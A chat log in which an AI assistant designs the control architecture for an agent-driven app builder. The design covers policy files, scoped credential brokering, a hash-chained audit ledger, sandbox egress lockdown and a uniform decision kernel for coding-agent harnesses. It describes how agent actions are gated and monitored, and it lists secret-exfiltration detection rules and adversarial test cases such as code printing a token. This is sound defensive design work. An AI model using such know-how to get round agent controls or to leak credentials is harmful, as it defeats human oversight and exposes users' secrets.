## prompt

read attached very carefully, how do you envision its authorization and declarative policy models fold to Miniapp Studio design and architecture following Fly Sprites architecture

## answer

# Folding Doorman + Custodian Authorization and Declarative Policy into Miniapp Studio

## The two patterns, unified

Doorman is one instance of the pattern. Custodian is that instance generalized and made harness-neutral. The unifying statement:

> **Something proposes. Authority you own decides. An executor you control acts. A ledger you own records it. The proposer may be a raw LLM loop or a full coding-agent harness — the decision layer treats them identically.**

Five invariants follow, evidenced in both systems:

1. **Propose/dispose separation** — the agent never executes directly; it emits a proposal
2. **Authority derived from identity, not claimed** — permissions come from which Sprite/session/role, not from prompt content
3. **Credentials brokered, not held** — provider keys stay in a gateway/broker; agents get scoped, short-lived credentials
4. **Context-minimal, fail-closed decisions** — the decision layer sees the action, not the persuasive context; unknown → deny or escalate
5. **Every decision leaves tamper-evident evidence** — a hash-chained receipt, not just an appended log line

Doorman's home/worker split, its `gate()` before `workers.run`, its connector-gateway credential model, and its DNS-level egress deny are all *instances* of these invariants. Custodian's Kernel + Guards + Paladin + ledger architecture is the same invariants abstracted so they apply to Codex, Claude Code, Hermes, or a raw LLM loop without change.

---

## What vision2.2 already does (do not reopen)

| vision2.2 element | Pattern it already implements |
|---|---|
| "Studio never invokes the agent" (§2.2) | Propose/dispose: agent is the proposer |
| Approval bound to Studio-derived digests, never agent prose (§9.2) | Context-minimal decisions |
| Validators are Studio-owned; agent self-report is provenance only (§7.2) | Authority derived from identity, not claimed |
| Credentials stay in Studio; agents never see them (§10.2 rule 1–2) | Credentials brokered (partially — see Fold 2) |
| Human merge authorizes release (§10.4) | Operator route for consequential action |
| Docker PG local, Neon prod, controlled promotion (§12) | Fail-closed environment separation |
| K1–K8 frozen (§20) | Execution safety is not agent-owned |
| "MCP alone is not a sandbox" (§10.3) | Honest about the seam — same as Doorman's "Jev is a classifier, not access control" |

The architecture is aligned. What's missing is **making the model explicit, declarative, and reusable** — the same way Doorman names its layers and puts enforcement in JSON policy files rather than scattered conditionals. The fold is about naming and formalizing, not re-architecting.

---

## The five folds

### Fold 1 — Declarative, operator-owned policy files

**v2.2 today:** capability envelope, budget, execution-class support, model allowlist, provider scope are enforced across `plan.submit`, `approve/`, and provider adapters — but scattered in Go code.

**Doorman/Custodian pattern:** every enforcement is a declarative JSON policy applied by infrastructure. Network policy, privileges policy, resource limits, connector allow/block lists, gate threshold — all in files owned by the operator, applied by Doorman's bootstrap script.

**Fold into Studio:** a single per-project `policies/<project>.json`, versioned and operator-owned:

```json
{
  "version": "1.0",
  "allowed_tools": ["framework.get", "skill.*", "intent.submit", "plan.submit",
                    "approval.request", "approval.status", "code.register",
                    "validate.run", "pr.prepare", "deploy.request", "handoff.get"],
  "execution_classes": ["A", "B"],
  "capability_envelope": {
    "providers": { "slack": { "scopes": ["chat:write"], "destinations": ["#ops-*"] } },
    "budget_cents_max": 5000
  },
  "approval_required": {
    "intent": "business_owner",
    "permissions": "data_owner",
    "release": "qualified_reviewer"
  },
  "validation": {
    "sandbox_placement": "fly_sprite",
    "egress_allowlist": ["proxy.golang.org", "sum.golang.org", "storage.googleapis.com",
                         "github.com", "codeload.github.com", "*.githubusercontent.com"],
    "egress_default": "deny",
    "golden_checkpoint": "studio-validation-golden@v1"
  },
  "models_allowed": ["claude-sonnet-*", "gpt-*"],
  "degraded_mode": "deny_all_protected"
}
```

Studio Core loads this at project registration, applies it consistently through every MCP tool, versions every change in SOS, and returns the current policy version in `project.state` so the agent knows the rules it operates under. Policy changes are audited rows, not code deployments.

### Fold 2 — Paladin-style credential broker

**v2.2 today:** Studio Core holds long-lived GitHub/Fly/Neon credentials in `~/.studio/config`, used across all operations. That is a standing credential — the exact anti-pattern Doorman's "no provider keys on workers" warns about and the exact risk Doorman documents as its "home Sprite is a single point of failure" gap.

**Doorman/Custodian pattern:** Doorman scopes tokens by Sprite name-prefix (`doorman-home` token only reaches `doorman-w-*`; CI token only reaches `doorman-home`). Custodian's Paladin brokers per-action scoped credentials.

**Fold into Studio:** Studio Core becomes the credential broker:

- **Master credentials** live in OS keychain (or encrypted-at-rest in a path the agent's shell cannot read), accessed only by the broker's minting path
- **Per-operation scoped tokens** minted on demand, bound to `(operation, resource-scope, expiry)`:
  - `pr.prepare` → GitHub token scoped to `(repo, "create-pull-request", 10 min)`
  - `deploy.request` → Fly token scoped to `(app-name, "create-machine-and-release", 30 min)`
  - `deploy.request` → Neon token scoped to `(project, "create-branch-and-apply-migrations", 30 min)`
- Tokens expire after the operation; the provider adapter holds them in memory only
- Every minting is an audit event: `{operation, scope, expires_at, issued_to}`

This is additive to `secrets/` — a broker layer on top of the existing custody discipline, not a replacement. It directly closes Doorman's documented "home Sprite can modify worker policies" gap: a compromised Studio Core can only mint scopes for operations it already knows about, each narrowly bounded.

### Fold 3 — Hash-chained audit ledger

**v2.2 today:** `audit_events` are durable rows but not cryptographically chained. Nothing prevents a compromised Studio process from `UPDATE`-ing history.

**Custodian:** "tamper-evident receipt per decision."

**Fold into Studio:** add two columns to `audit_events`: `prev_hash TEXT`, `this_hash TEXT = SHA256(prev_hash || canonical_event_payload)`. Periodic Merkle roots published to a separately-hardened table or a signing service.

New MCP tool `studio.audit.verify({from_id, to_id})` walks the chain and returns `{valid: bool, broken_at: id?, merkle_root: string}`. This is a small schema change with a large honesty payoff: under compromise, tampering becomes provable, not just suspected. Phase 4's red-team battery gains a new attack class: "attempt to rewrite an audit row and confirm `audit.verify` catches it."

### Fold 4 — Explicit fail-closed degraded mode

**v2.2 today:** silent about what happens when a subsystem is degraded.

**Doorman:** explicitly documents "without Jev, there is no screen and no gate, workers are the only layer" and marks it as a known gap. That honesty is the model.

**Fold into Studio:** a degraded-mode policy section in `policies/<project>.json` (see Fold 1) enforced as code:

| Degraded subsystem | Behavior |
|---|---|
| Approval surface offline | Protected operations **deny**; no fall-through to agent assertion |
| Validator suite incomplete | Validation status is **INCOMPLETE**, never PASS (already implied by v2.2 §10.2 rule 15 — make it explicit in the state enum) |
| Policy file unreadable | All protected operations **deny** until policy loads |
| Neon unreachable during `deploy.request` | Deploy **halts** with typed error; no partial deploy |
| Agent-supplied field contradicts stored state | **Deny** with `conflict`; log for security review |
| Second-agent contract mismatch (Phase 4 smoke) | Contract fix + both-agents re-run (already in v2.2 §16 Phase 4; add a degraded-mode test) |

Phase 1 exit criteria gains a **degraded-mode matrix**: kill each subsystem mid-flow, verify fail-closed behavior.

### Fold 5 — Sandbox egress lockdown + golden checkpoint for validation

**v2.2 today:** "disposable restricted sandboxes / Fly Builder Sprites" (Phase 2 work item V2P2-05) — directionally correct but underspecified.

**Doorman:** concrete recipe — DNS-level deny-all-except-allowlist, golden checkpoint restored per run, `minimal` privileges profile with `noNewPrivileges`, 2 GB memory cap.

**Fold into Studio:** validation sandbox policy becomes a Phase 0 ADR deliverable (candidate in Fold 1's `validation` block). Phase 2 implementation:

1. Provision a `studio-validation-golden` Sprite with Go toolchain + canonical template scaffold
2. Snapshot as a golden checkpoint
3. Per validation run: restore golden → apply egress policy → run Studio validators → discard state
4. Copy the exit-report and evidence back to Studio SOS; destroy any temporary state

The result: **a compromised `go.mod` in generated Miniapp code cannot exfiltrate Studio's Neon DSN, GitHub token, or Fly credential** — the sandbox cannot reach them at DNS level. This is the concrete mechanism behind vision2.2 §10.3's promise and closes the "untrusted code where credentials live" risk explicitly.

---

## Fly Sprites architecture mapping

The pattern slots into existing Fly primitives without new infrastructure:

| Pattern element | Fly primitive |
|---|---|
| Home/worker split | Studio process (laptop or eventual Fly Machine) + validation Sprites |
| Egress lockdown | Fly Sprite network policy (Doorman's `policies/*.json` → Studio's `validation.egress_allowlist`) |
| Privilege containment | Fly Sprite privileges policy (`minimal` profile + `noNewPrivileges`) |
| Resource cap | Fly Sprite resources policy (memory, CPU) |
| Scoped tokens | Fly org-scoped tokens per prefix + Paladin-style short-lived provider tokens |
| Golden checkpoint | Fly Sprite checkpoints (create once, restore per run) |
| Credential gateway | Fly Sprites connector gateway (provider creds outside the Sprite) |
| Machine vs Sprite split | Preserved exactly: Sprites for validation/build, Machines for production Miniapps |

The architectural point: **Fly provides the isolation substrate; Studio Core provides the propose/dispose/execute/receipt discipline.** Doorman conflates the two (Jev as decision layer + Sprite policies as enforcement). Studio should keep them separate and named — that's what makes the same discipline reusable across validation, deployment, and any future sandboxed operation.

---

## What this implies for the plan (additive, not a reopening)

**Add to Phase 0 (as ADRs recorded in V2P0-02):**

- **ADR-POLICY-FILES** — declarative per-project policy format, versioning, operator ownership
- **ADR-CREDENTIAL-BROKER** — OS-keychain master credentials + per-operation scoped token minting
- **ADR-AUDIT-LEDGER** — hash-chained `audit_events`, Merkle checkpoints, `audit.verify` tool
- **ADR-DEGRADED-MODE** — explicit fail-closed matrix per subsystem, tested in Phase 1
- **ADR-VALIDATION-SANDBOX** — golden checkpoint, DNS-level egress deny, `noNewPrivileges`, resource caps

**Add to Phase 1 deliverables (V2P1-10..13):**

- Policy file schema + loader + `policy:verify` CLI
- Credential broker implementation (extends `secrets/`)
- Hash-chained audit ledger migration + `audit.verify` tool + red-team test (rewrite-detection)
- Degraded-mode matrix test suite

**Add to Phase 2 deliverables (V2P2-08):**

- Validation sandbox with golden checkpoint + egress lockdown
- Malicious-`go.mod` test: confirm no `go.sum`-supplied dependency can reach Neon/Fly/GitHub credentials at DNS level

None of these requires reopening K1–K8, T1, API v3, SG-1, OD-1/OD-2, or the approval-presence mechanism. They are additive disciplines that name and formalize what v2.2 already implies.

---

## Honest gaps this reveals in v2.2

1. **Studio Core remains a single point of failure.** Doorman's "home Sprite can modify worker policies" is the same class of gap. The credential broker (Fold 2) reduces blast radius; a full split of the broker into a separately-hardened process is post-MVP work.

2. **LLM-based checks are quality signals, not controls.** v2.2 §10.2 rule 7 says this. The Doorman pattern is a reminder: **Jev is a filter, Sprite policies are the wall.** For Studio: **the agent's self-report is a filter, the Studio validators are the wall.** The plan already encodes this; the fold makes the language consistent across every section.

3. **The local agent cannot be fully sandboxed.** Doorman's model assumes the agent runs on a Sprite. v2.2's model runs the agent on the user's laptop. Same invariant, different substrate. vision2.2 §10.3's honesty is correct and must be preserved: **if the local host cannot keep credentials out of the agent's reach, do not grant credentials — defer credential-touching operations to Fly Builder Sprites.** This may pull V2P3-05 deploy behind an "O2 verdict requires Sprite placement" decision, which the plan already prices as R2.

4. **Path allowlists match paths, not methods.** Doorman has this gap documented. Studio's GitHub adapter must enforce **method-level** restrictions in code — path allowlist alone is insufficient. This becomes a Phase 3 code-review checklist item, not a policy file.

5. **Restoring a checkpoint ends the Sprite.** Doorman documents this explicitly (about 3 seconds on a small overlay). Studio's validation restore must be designed as a two-Sprite dance (restore golden → run validators), never a self-restore, because the Studio process is not the validation Sprite. This is already structurally true in v2.2's architecture; the fold makes the operational recipe explicit.

---

## One-sentence summary

**Fold Doorman and Custodian into Miniapp Studio by making the propose/dispose/execute/receipt pattern explicit and declarative: per-project policy files owned by the operator, a Paladin-style credential broker that mints per-operation scoped tokens, a hash-chained audit ledger with tamper detection, an explicit fail-closed degraded-mode matrix, and Fly-Sprite validation sandboxes with DNS-level egress deny and golden checkpoint restore — all additive to the frozen v2.2 architecture, formalized as Phase 0 ADRs and Phase 1–2 deliverables, without reopening any frozen contract or approval decision.**


## prompt

revise your plan above, credentials stay in Fly Sprites connector model but for miniapps deployed to Fly Machines, we have no such model, how do you revise your plan above.

## answer

# Revised Plan: Credential Custody Across Sprites and Machines

## The correction that changes Fold 2

My previous plan treated "credentials brokered by Studio" as a single pattern applied uniformly. It is not. The two Fly substrates have structurally different credential models, and conflating them would produce an unworkable design on one side.

| Substrate | Credential model | Who can see the secret | Blast radius if compromised |
|---|---|---|---|
| **Fly Sprites** | Connector gateway — credentials stored once in the org vault, injected at request time by the Sprites gateway. Sprites **never see the token** (403 from workers). | Nobody inside the Sprite. The gateway attaches the credential to outbound provider calls. | A compromised Sprite cannot exfiltrate a credential it never held. |
| **Fly Machines** | **App-level secrets** — encrypted at rest in the vault, decrypted by the host agent at boot, injected into the Machine as **environment variables**. | The Miniapp process can read them via `os.Getenv`. | **A compromised Miniapp can log, transmit, or exfiltrate its own secrets.** Fly's own docs warn: "People with deploy access can deploy code that reads secret values and prints them to logs." |

There is **no Sprites-connector equivalent for Fly Machines**. The search confirms it: Connectors are a Sprites-specific gateway, storing the credential in the org database and routing via the Sprites gateway; Machines get vault-encrypted env-var injection at boot. A Miniapp cannot say "I'll just use the connector gateway" — that endpoint answers only to authenticated Sprites.

This means Fold 2 must be **split into two custody tracks**. The design principle stays the same ("credentials brokered, not held by the agent"), but the *broker's relationship to the runtime* differs.

---

## Revised Fold 2 — two custody tracks

### Track A: Sprites (validation, previews, builder)

Unchanged from the previous plan. The Paladin-style broker mints per-operation scoped tokens for anything running in a Sprite; Sprites also get the connector gateway for provider calls, so the token never enters the Sprite.

This track covers: validation sandboxes, adversarial test workers, preview deploys, any future agent-authored code execution.

### Track B: Machines (deployed Miniapps)

The broker's role becomes **deploy-time secret injection with app-per-Miniapp isolation**, not runtime brokering.

**The pattern:**

1. Studio Core holds master credentials in the OS keychain (never in `~/.studio/config` in plaintext).
2. When `deploy.request` is approved, Studio Core **mints the Miniapp's runtime secrets** — either the provider's credential itself (if the Miniapp needs to authenticate directly), or a **Studio-scoped, rotation-limited derivative** (e.g., a dedicated Slack bot token minted for this Miniapp, not the agency's master token).
3. Studio Core calls `fly secrets set -a <miniapp-app> <NAME>=<value>` against the **Miniapp's own Fly app** (one app per Miniapp).
4. The secret is stored in Fly's encrypted vault, injected into the Miniapp's Machines at boot as env vars, and **only visible to that Miniapp's processes**.
5. Studio Core **never persists the derived secret** — it mints, injects, and discards. If rotation is needed, `studio secrets rotate <miniapp>` re-mints and re-injects, triggering a rolling restart.
6. Studio Core records an audit event (`secrets.injected {app, names, digests, minted_from}`) — **names and digests only, never values**.

**Why app-per-Miniapp matters:** Fly's own guidance is explicit — "your secrets live at the app level: a compromised user app cannot see other user apps' secrets." If two Miniapps shared one app, a compromised Miniapp would read the other's env. **One app per deployed Miniapp is a security invariant, not a deployment convenience.**

---

## The residual risk that Fly secrets cannot eliminate

Even with app-per-Miniapp isolation, **the deployed Miniapp process holds its own credential in plaintext env**. Fly's docs state this plainly: "secrets are available to your application code as environment variables. People with deploy access can deploy code that reads secret values and prints them to logs."

This is a *weaker guarantee than Sprites*, and the plan must say so. What it means for Miniapp Studio:

| Risk | Mitigation |
|---|---|
| Generated code logs its env vars (accidental or malicious) | **Secret-exfiltration validator** (new): scans generated Miniapp code for `os.Getenv` patterns followed by log/HTTP writes; rejects on match. Runs in Phase 2 alongside build/admission. |
| A compromised Miniapp exfiltrates its Slack token | **Per-Miniapp derived credentials**: Studio mints a dedicated token for *this* Miniapp, not the agency master. Blast radius = one Slack workspace scope, revocable independently. |
| Secrets leak via Miniapp's own database | **K1–K8 and the runtime contract** already forbid credentials in Miniapp business data (§20 of vision2.2). Add a validator that scans migration files and DDL for credential-shaped columns. |
| A compromised Miniapp reads *another* Miniapp's secrets | **App-per-Miniapp** isolation (Fly primitive). Studio must never deploy two Miniapps into one app. |
| Handoff leaves Studio as a permanent credential dependency | **Post-handoff independence**: the Miniapp owns the injected secret at runtime. Studio is not in the request path. Rotations are explicit `studio secrets rotate` operations, not a live broker. This satisfies vision2.2 §9.3's handoff boundary. |

The honest framing for the MVP: **Track B gives *app-scoped* custody, not *request-scoped* custody.** For Miniapps that require request-scoped custody (the provider credential never touches the runtime), the plan needs a third pattern — covered next.

---

## Optional Track C: In-app credential proxy (for high-assurance Miniapps)

For Miniapps that genuinely need Sprites-grade custody but must run on a Machine (e.g., a customer-facing Slack bot that cannot tolerate its token being in an env var), the template can include a **sidecar proxy within the same Fly app**:

```
Miniapp Fly app
├── miniapp-app (the generated Go program)  ← no credentials in env
└── credential-proxy (Studio-owned template) ← holds the credential in env,
                                                exposes localhost:port,
                                                allowlists provider destinations,
                                                logs every call
```

The Miniapp calls `http://localhost:port/slack/chat.postMessage`; the proxy attaches the credential and forwards. The Miniapp's process never sees the token. The credential is still in a Fly secret — but scoped to the *sidecar* process, not the Miniapp process, and the sidecar is a fixed, reviewed template, not generated code.

**This is not MVP scope.** It is a Phase 5+ optional template for high-assurance Miniapps. The plan should:

- Name it in the anti-bloat register as deferred.
- Reserve a `credential_isolation: "app_env" | "sidecar_proxy"` field in `runtime_contract` so the choice is explicit per Miniapp.
- Not build the proxy template until a customer requirement forces it.

---

## Revised policy-file schema (Fold 1 addendum)

The per-project `policies/<project>.json` needs to reflect the split:

```json
{
  "version": "1.0",
  "credential_custody": {
    "sprites": {
      "mode": "connector_gateway",
      "sprites_prefix_allowlist": ["studio-validate-*", "studio-preview-*"]
    },
    "machines": {
      "mode": "fly_app_secrets",
      "app_isolation": "one_app_per_miniapp",
      "derived_credentials": true,
      "rotation_policy": {
        "on_deploy": "re_mint",
        "max_age_days": 90,
        "require_audit_event": true
      },
      "sidecar_proxy": "deferred_phase_5"
    },
    "validator_scan": {
      "forbid_env_logging": true,
      "forbid_env_http_export": true,
      "forbid_credentials_in_migrations": true
    }
  }
}
```

This keeps the "operator owns the policy, Studio enforces it" discipline from Doorman's JSON files while making the two custody tracks explicit rather than assumed.

---

## Revised Phase 0 / Phase 3 deliverables

**Phase 0 (added ADR and spike):**

- **ADR-CREDENTIAL-CUSTODY-SPLIT** — documents Sprites gateway vs Machines secrets as two distinct tracks with different guarantees, and rules that app-per-Miniapp is mandatory.
- **Spike: Fly Machines secret-injection round-trip** — prove `fly secrets set` → Machine boot → env var visible → rolling restart on rotation works end-to-end against a throwaway app. Verify the app-level isolation claim (two apps, cross-app env read fails).

**Phase 3 (added deliverables, replacing parts of my earlier Fold 2):**

- **V2P3-08: Deploy-time secret injection** — `deploy.request` mints per-Miniapp derived credentials, calls `fly secrets set` against the Miniapp's own app, records audit event with names+digests only.
- **V2P3-09: `studio secrets rotate`** — explicit rotation command; re-mints, re-injects, triggers rolling restart, audits.
- **V2P3-10: App-per-Miniapp enforcement** — `deploy.request` refuses if the target Fly app hosts more than one Miniapp (checked against SOS `deployments` table).
- **V2P3-11: Secret-exfiltration validator** — scans generated code for `os.Getenv` + log/HTTP patterns; runs in Phase 2 validation suite and again before `pr.prepare`.

**Phase 4 (added adversarial cases):**

- Attempt to deploy a second Miniapp into an existing Miniapp's app → refused.
- Generated code that reads `SLACK_TOKEN` and `fmt.Println`s it → validator rejects before PR.
- Miniapp A's Machine calls Miniapp B's provider API with A's token → provider rejects (different derived token, different scope).
- `fly secrets list` on the Miniapp app returns names+digests only; values never in Studio logs or SOS.

---

## What stays unchanged from the previous plan

- **Fold 1** (declarative policy files) — unchanged; the schema above just adds the `credential_custody` block.
- **Fold 3** (hash-chained audit ledger) — unchanged; every `fly secrets set` and every rotation is a chained audit event.
- **Fold 4** (degraded-mode matrix) — add one row: "Fly API unreachable during secret injection → deploy halts, no partial injection, no partially-configured Miniapp."
- **Fold 5** (validation sandbox egress lockdown) — unchanged; this is the Sprites track and remains the strong-isolation path for untrusted code.
- All frozen contracts (K1–K8, API v3, T1, SG-1, OD-1, OD-2, approval-presence) — untouched.

---

## The one-sentence revision

**Credentials are brokered by Studio in both tracks, but the broker's relationship to the runtime differs: Sprites get request-scoped custody via the connector gateway (the Sprite never sees the token), while Machines get app-scoped custody via deploy-time `fly secrets set` into a one-Miniapp-per-app Fly app (the Miniapp does see the token, so Studio mints derived credentials, enforces app isolation, scans generated code for exfiltration, and makes the residual risk explicit in the runtime contract) — with an in-app sidecar proxy reserved as a deferred higher-assurance option for Miniapps that cannot tolerate env-var custody.**


## prompt

how does the design of Miniapp Studio enable us to interface with harness like Claude Code, Codex, Hermes etc just like Custodian Kernel? how do you unify the general principle behind Doorman which owns the agent loop and Custodian Kernel which outsource the agent loop to the harness

## answer

# Unifying Doorman and Custodian Under Miniapp Studio

## The unification in one sentence

**Doorman is Studio owning the agent loop. Custodian is Studio outsourcing the agent loop. Miniapp Studio is one kernel that does both — because the kernel evaluates proposals, and the loop is a swappable concern external to it, regardless of whether it runs inside Studio or in someone else's harness.**

Vision2.2 sits squarely in the Custodian pattern (§2.2: agent drives, Studio responds via MCP). The question is how to unify that with Doorman's owned-loop model — and how the design supports all the harnesses (Claude Code, Codex, Hermes) without per-harness divergence.

The answer is that the two patterns differ only in *who produces proposals*, not in *how proposals are decided, executed, or recorded*. Miniapp Studio formalizes the invariant, and every harness — including a future embedded one — plugs into the same five-layer kernel.

---

## The five-layer kernel abstraction

Both Doorman and Custodian instantiate these five layers. Neither has all five separated cleanly; the discipline is making them explicit.

| Layer | Responsibility | Doorman implements it as | Custodian implements it as |
|---|---|---|---|
| **Propose** | Emit a typed action request | LLM tool call inside Studio's loop | Harness emits via its native protocol |
| **Channel** | Normalize to canonical action schema | Function-call interception | Harness Guard adapter |
| **Decide** | Policy → allow / deny / escalate | `gate()` + Jev classifier | Custodian Kernel policy engine |
| **Execute** | Perform the action, isolated | `workers.run` on worker Sprite | Guard-controlled executor |
| **Receipt** | Tamper-evident record | Audit log (not chained) | Kernel ledger (hash-chained) |
| **Authority** | Derive permissions from identity | Sprite name-prefix token scoping | Session/agent identity in kernel |
| **Credentials** | Broker, don't hold | Connector gateway | Paladin broker |

Vision2.2 already implements most of these, but the *propose* and *channel* layers are implicit — they are assumed to be "MCP tools called by the agent." That's true but underspecified. Naming them makes the pattern reusable.

---

## Three proposal modes, one kernel

The propose layer is where Doorman and Custodian differ. Miniapp Studio should support three modes, all speaking the same MCP contract:

| Mode | Who runs the loop | When | vision2.2 status |
|---|---|---|---|
| **External native** | User's harness (Claude Code, OpenCode) speaks MCP directly | Default MVP | §14.1, §16.1 |
| **External adapted** | User's harness (Codex, Hermes) via thin protocol adapter | Phase 4 smoke, Phase 5 expansion | §15 Phase 4, Phase 5 |
| **Embedded** | Studio ships its own agent loop (Doorman-style), calling the same MCP tools internally | Post-MVP opt-in | Excluded from MVP by §14.4 — this would be a formal roadmap amendment |

All three modes:
1. **Propose** an action via the MCP contract
2. Pass through the same **Channel** (schema validation, tool allowlist)
3. Hit the same **Decision** layer (policy engine, operator route)
4. Execute through the same **Executor** (provider adapters, validators, credential broker)
5. Produce the same **Receipt** (hash-chained audit)
6. Derive the same **Authority** (from project binding, not from the proposer's claims)

The design consequence: **the kernel does not care who the proposer is**. Whether an embedded loop inside Studio or an external Claude Code session emits `deploy.request`, the same pipeline runs, the same gates apply, the same evidence accumulates.

---

## How Custodian Kernel maps to Miniapp Studio

Custodian's components map cleanly — mostly because vision2.2 already has the pieces, just unnamed:

| Custodian concept | Miniapp Studio equivalent | Where in v2.2 |
|---|---|---|
| **Custodian Kernel** | Studio Core's Decision + Receipt + Authority layers | §6 Studio Core |
| **Codex Guard / Claude Guard / Hermes Guard** | MCP contract itself — no per-harness adapter needed | §8 MCP surface |
| **Paladin credential broker** | Two-track broker (Sprites gateway / Machines app-secrets) | Fold 2 (previous plan) |
| **Tamper-evident receipt chain** | Hash-chained `audit_events` | Fold 3 (previous plan) |
| **Operator route** | Three-approval model + qualified human merge | §9.3 |
| **Provider-neutral policy** | Declarative `policies/<project>.json` | Fold 1 (previous plan) |

The key structural insight: **Custodian needs Guards because each harness speaks a different native protocol. Miniapp Studio does not — because the MCP contract IS the Guard.** Every harness that speaks MCP is already normalized. The "adapter" only exists for harnesses that don't speak MCP natively (Codex, Hermes may need thin adapters), and even those adapt at the transport level, not the semantic level.

That is a genuine simplification over Custodian: because vision2.2 chose MCP as the primary interface, the Guard layer collapses into the MCP server. There is no per-harness policy logic — only per-harness transport plumbing.

---

## How Doorman maps to Miniapp Studio

Doorman's components map equally cleanly:

| Doorman concept | Miniapp Studio equivalent | Design difference |
|---|---|---|
| **`doorman-home`** (agent, secrets, orchestration) | Studio Core + an **embedded MCP client loop** (post-MVP) | Same responsibilities, same separation from executors |
| **`doorman-w-*` workers** | Validation sandboxes (Fly Sprites) + provider executors | Same isolation primitive (Fly) |
| **`gate()`** (Jev classifier) | Studio Decision layer (deterministic policy + optional classifier signals) | Doorman's gate is probabilistic; Studio's is policy-first, classifier-as-input |
| **Connector gateway** | Credential broker Track A (Sprites) | Same model |
| **Worker network policy** | Validation sandbox egress lockdown | Same model |
| **Golden checkpoint** | `studio-validation-golden@v1` Sprite checkpoint | Same model |
| **In-memory audit** | Hash-chained ledger | Doorman gap; Studio closes it |

If Miniapp Studio later ships an embedded loop, it **does not bypass MCP** — it becomes another MCP client speaking to its own server. That is what makes the unification clean: embedded mode is not a new architecture, it is a new client of the existing one.

---

## The design principles that unify them

Four principles apply to both patterns; vision2.2 already encodes three of them and needs to formalize the fourth:

**1. Propose/dispose separation** — the proposer never executes. Already in vision2.2 §2.2 ("Studio never invokes the agent") but needs symmetric formalization ("the agent never invokes executors directly — it invokes the proposal channel").

**2. Authority derived from identity, not claimed** — permissions come from project binding, not from prompt content. In vision2.2 §9.2 (Studio derives approval facts) and §10.2 rule 4 (T0 for consequential operations). Should be extended to: **every MCP write tool derives authority from project + session binding, never from request-body fields**.

**3. Credentials brokered, not held** — already in Fold 2's two tracks.

**4. Proposal layer is swappable** — *this is the new formalization*. Vision2.2 implies it but does not name it. Naming it makes the design extensible to embedded mode and to future harnesses without re-architecture.

---

## What the plan needs to add

The vision and plan are architecturally correct. The gap is that the propose/channel/decide/execute/receipt pipeline is scattered across individual tool implementations rather than being a named, uniform kernel structure.

### Phase 0 additions (two ADRs)

**ADR-PROPOSAL-CHANNEL** — formalizes the pipeline:
- Every MCP write tool follows propose → validate → decide → approve-if-required → execute → receipt
- The `Channel` layer is the MCP server's schema + auth + tool-allowlist validation
- The `Decision` layer is policy evaluation (deterministic rules + optional classifier signals, never classifier-as-authority)
- The `Executor` layer is per-action-type (DB write for `intent.submit`; validator run for `validate.run`; provider adapter for `pr.prepare`/`deploy.request`)
- The `Receipt` layer is the hash-chained ledger, emitted at each stage transition
- Every tool implementation MUST follow this shape — no tool hand-rolls its own pipeline

**ADR-AGENT-LOOP-MODES** — formalizes the three modes:
- External native (default, MVP)
- External adapted (Phase 4 smoke, Phase 5 expansion)
- Embedded (excluded from MVP per §14.4; explicit amendment required to add)
- All three speak the same MCP contract — the loop is external to the kernel by design

### Phase 1 additions

- Refactor each write tool to use the unified pipeline (extract shared `Propose → Decide → Execute → Receipt` helper)
- Each stage transition writes an audit event (currently some stages are implicit)
- `studio.project.state` returns the current pipeline stage for in-flight operations (which proposals are pending decision, which are awaiting approval, which are executing)
- Test each write tool's pipeline independently: propose-with-invalid-schema rejected at Channel; propose-violating-policy rejected at Decision; propose-requiring-approval blocked at Operator gate; execution failure produces typed receipt

### Phase 4 additions

- Second-harness smoke becomes a formal **Custodian-adapter smoke**: prove that a harness the user did not pre-configure works against the frozen contract (this is already planned, just reframed as the Custodian pattern validation)
- Explicit test: **no harness-specific code paths in Studio Core** — the kernel treats every MCP client identically

### Reserve embedded mode for post-MVP

Embedded mode is a **post-MVP opt-in** per §14.4. When added, it must:
- Reuse the same MCP contract (studio core calls its own MCP server)
- Not introduce a new orchestration authority
- Not bypass the Decision layer
- Be off by default in every project's policy file

Adding it later is a roadmap amendment, not a re-architecture. That is the payoff of the unified abstraction.

---

## Why this is compatible with vision2.2's constraints

This does not reopen any frozen decision:

- **§2.2 "Studio does not invoke the agent"** — preserved. The default is external. Embedded mode does not invoke the user's agent; it runs Studio's own loop, which is a different thing. That distinction is exactly what ADR-AGENT-LOOP-MODES formalizes.
- **§14.4 "No Studio-provided or Studio-selected coding agent"** — preserved for MVP. Embedded mode stays excluded; it becomes a post-MVP feature with its own gate.
- **§10.3 "MCP alone is not a sandbox"** — preserved. The kernel evaluates proposals; enforcement still requires Fly isolation, policy files, and executors. Naming the pipeline does not weaken the enforcement boundary.
- **§16.1 "Create/build/modify work begins in the user's chosen coding agent"** — preserved. The primary mode remains external native. The other two modes are additions, not replacements.
- **All frozen contracts (K1–K8, API v3, T1, SG-1, OD-1, OD-2)** — untouched. The pipeline formalization is control-plane structure, not Miniapp execution semantics.

---

## The one diagram that captures the unification

```
                    ┌─────────────────────────────────┐
                    │  PROPOSE (swappable)            │
                    │                                 │
   Embedded loop ───┤                                 │
   (post-MVP,       │   MCP contract ← canonical      │
    Studio-owned,   │                                 │
    Doorman-style)  │   ▲       ▲         ▲           │
                    │   │       │         │           │
   Claude Code ─────┼───┘       │         │           │
   (native)         │           │         │           │
                    │   Codex ──┘         │           │
                    │   adapter           │           │
                    │              Hermes ┘           │
                    │              adapter            │
                    └─────────────┬───────────────────┘
                                  │
                    ┌─────────────▼───────────────────┐
                    │  CHANNEL  — schema, auth,       │
                    │             tool allowlist      │
                    └─────────────┬───────────────────┘
                                  │
                    ┌─────────────▼───────────────────┐
                    │  DECIDE  — policy + classifier  │
                    │            signals + operator   │
                    │            route                │
                    └─────────────┬───────────────────┘
                                  │
                    ┌─────────────▼───────────────────┐
                    │  EXECUTE — provider adapters,   │
                    │            validators, DB,      │
                    │            credential broker    │
                    └─────────────┬───────────────────┘
                                  │
                    ┌─────────────▼───────────────────┐
                    │  RECEIPT — hash-chained ledger  │
                    └─────────────────────────────────┘
```

Doorman populates the PROPOSE box with its own internal loop. Custodian populates it with harnesses. Miniapp Studio treats the box as **pluggable by contract** — and the rest of the pipeline is identical.

---

## The formula the plan should record

**Miniapp Studio is a Custodian-style kernel whose proposal channel is MCP. Any harness that speaks MCP is a first-class client. Doorman-style embedded agents, if added later, are additional MCP clients calling the same server. The kernel decides, executes, and receipts identically for all of them — that is what makes the pattern unified, and it is why adding a new harness or an embedded loop is a configuration change, not a re-architecture.**

